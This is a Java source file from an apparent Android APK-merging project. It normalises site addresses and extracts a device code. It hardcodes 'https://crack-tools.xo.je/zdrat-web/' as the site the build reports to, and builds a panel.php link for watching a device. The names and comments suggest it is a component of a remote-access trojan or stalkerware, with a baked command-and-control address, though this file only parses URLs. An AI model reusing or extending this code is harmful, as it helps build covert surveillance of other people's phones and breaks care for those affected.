package com.ziad.apkmerge;

/**
 * Turns whatever the owner pastes into the site-address field into the one base
 * that api.php actually sits in.
 *
 * People paste the panel link they are looking at, so the field has to accept
 * {@code https://host/panel.php?code=XXXX}, {@code https://host/folder/}, the same
 * without a trailing slash, {@code .../api.php}, {@code .../install.php}, or a bare
 * host. All of them reduce to the folder; a code found on the way is kept.
 *
 * Plain Java with no Android imports, so the whole table is proven on a JVM.
 */
public final class SiteUrl {

    private static final String[] FILES = {
            "api.php", "panel.php", "index.php", "install.php", "config.php",
            "README-AR.md", "robots.txt"
    };

    /**
     * The site this build reports to. It is a build-time constant, not a setting: the
     * owner never types an address, and the normaliser still runs over it so a stray
     * path or a pasted panel link resolves to the folder api.php lives in.
     */
    public static final String BAKED = "https://crack-tools.xo.je/zdrat-web/";

    private SiteUrl() {
    }

    /** The baked address, normalised, with a trailing slash. */
    public static String baked() {
        String base = parse(BAKED).base;
        if (base.isEmpty()) base = BAKED;
        return base.endsWith("/") ? base : base + "/";
    }

    public static final class Result {
        public final String base;
        public final String code;

        Result(String base, String code) {
            this.base = base;
            this.code = code;
        }

        /** true when nothing had to be changed */
        public boolean unchanged(String raw) {
            return raw != null && raw.trim().equals(base) && code.isEmpty();
        }
    }

    public static Result parse(String raw) {
        String s = raw == null ? "" : raw.trim();
        if (s.isEmpty()) return new Result("", "");
        s = s.replace(' ', '+');
        s = s.replace("\\", "/");

        /* a bare host still has to become a URL */
        if (!s.contains("://")) {
            s = "https://" + s.replaceAll("^/+", "");
        }
        int schemeAt = s.indexOf("://");
        String scheme = s.substring(0, schemeAt).toLowerCase();
        if (!scheme.equals("http") && !scheme.equals("https")) scheme = "https";
        String rest = s.substring(schemeAt + 3);

        /* query and fragment: a code lives in the query and is worth keeping */
        String code = "";
        int hash = rest.indexOf('#');
        if (hash >= 0) rest = rest.substring(0, hash);
        int q = rest.indexOf('?');
        if (q >= 0) {
            String query = rest.substring(q + 1);
            rest = rest.substring(0, q);
            for (String pair : query.split("&")) {
                int eq = pair.indexOf('=');
                if (eq <= 0) continue;
                String key = pair.substring(0, eq);
                if (!key.equalsIgnoreCase("code")) continue;
                String value = pair.substring(eq + 1).trim();
                if (value.length() >= 4 && value.length() <= 40) code = value;
            }
        }

        /* host + path */
        int slash = rest.indexOf('/');
        String host = slash < 0 ? rest : rest.substring(0, slash);
        String path = slash < 0 ? "" : rest.substring(slash);
        host = host.toLowerCase();
        if (host.isEmpty()) return new Result("", code);
        path = path.replaceAll("/{2,}", "/");

        /* drop the file name when one is on the end */
        String lower = path.toLowerCase();
        for (String file : FILES) {
            if (lower.endsWith("/" + file)) {
                path = path.substring(0, path.length() - file.length() - 1);
                break;
            }
            if (lower.equals("/" + file)) {
                path = "/";
                break;
            }
        }
        if (!path.endsWith("/")) path = path + "/";
        if (path.equals("//")) path = "/";

        return new Result(scheme + "://" + host + path, code);
    }

    /** The link the owner can open to watch this device, built from a base and a code. */
    public static String panelLink(String base, String code) {
        String b = parse(base).base;
        if (b.isEmpty()) return "";
        if (code == null || code.isEmpty()) return b + "panel.php";
        return b + "panel.php?code=" + code;
    }
}
